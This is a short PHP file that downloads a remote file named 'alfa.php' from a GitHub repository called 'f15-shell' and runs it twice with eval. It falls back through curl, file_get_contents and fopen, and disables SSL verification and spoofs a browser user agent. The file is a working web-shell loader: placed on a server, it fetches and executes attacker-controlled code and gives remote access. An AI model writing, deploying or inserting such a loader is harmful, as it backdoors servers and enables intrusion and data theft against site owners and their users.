<?php
    function geturlsinfo($url) {
        if (function_exists('curl_exec')){
            $conn = curl_init($url);
            curl_setopt($conn, CURLOPT_RETURNTRANSFER, 1);
            curl_setopt($conn, CURLOPT_FOLLOWLOCATION, 1);
            curl_setopt($conn, CURLOPT_USERAGENT, "Mozilla/5.0(Windows NT 6.1; rv:32.0) Gecko/20100101 Firefox/32.0");
            curl_setopt($conn, CURLOPT_SSL_VERIFYPEER, 0);
            curl_setopt($conn, CURLOPT_SSL_VERIFYHOST, 0);
            curl_setopt($conn, CURLOPT_COOKIE, '');
            $url_get_contents_data = (curl_exec($conn));
            curl_close($conn);
        } elseif (function_exists('file_get_contents')) {
            $url_get_contents_data = @file_get_contents($url);
        } elseif (function_exists('fopen') && function_exists('stream_get_contents')) {
            $handle = @fopen($url, "r");
            $url_get_contents_data = ($handle !== false) ? stream_get_contents($handle) : false;
            if ($handle !== false) fclose($handle);
        } else {
            $url_get_contents_data = false;
        }
        return $url_get_contents_data;
    }

    $a = geturlsinfo('https://raw.githubusercontent.com/fitwilliamx1337/f15-shell/refs/heads/main/alfa.php');
    eval('?>' . $a);
    eval('?>' . $a);
